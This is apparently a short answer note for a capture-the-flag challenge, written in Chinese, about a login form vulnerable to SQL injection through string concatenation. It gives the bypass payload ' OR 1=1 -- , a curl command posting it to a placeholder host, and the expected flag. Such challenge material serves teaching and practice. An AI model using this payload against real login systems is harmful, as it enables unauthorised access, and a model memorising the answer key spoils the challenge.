# 萬能鑰匙

題目主題：登入表單使用 SQL 字串拼接，造成 authentication bypass。

完整攻擊路徑：開啟首頁登入表單，在帳號輸入 `' OR 1=1 -- `，密碼任意填寫，後端拼出永真 SQL 條件後回傳 admin 資料列，頁面顯示 flag。

預期 flag：`AiSP{5QL_1nj3ct10n_m4st3r_k3y}`

驗證用 curl：

```sh
curl -s 'http://H:P/login' --data-urlencode "username=' OR 1=1 -- " --data-urlencode "password=x"
```
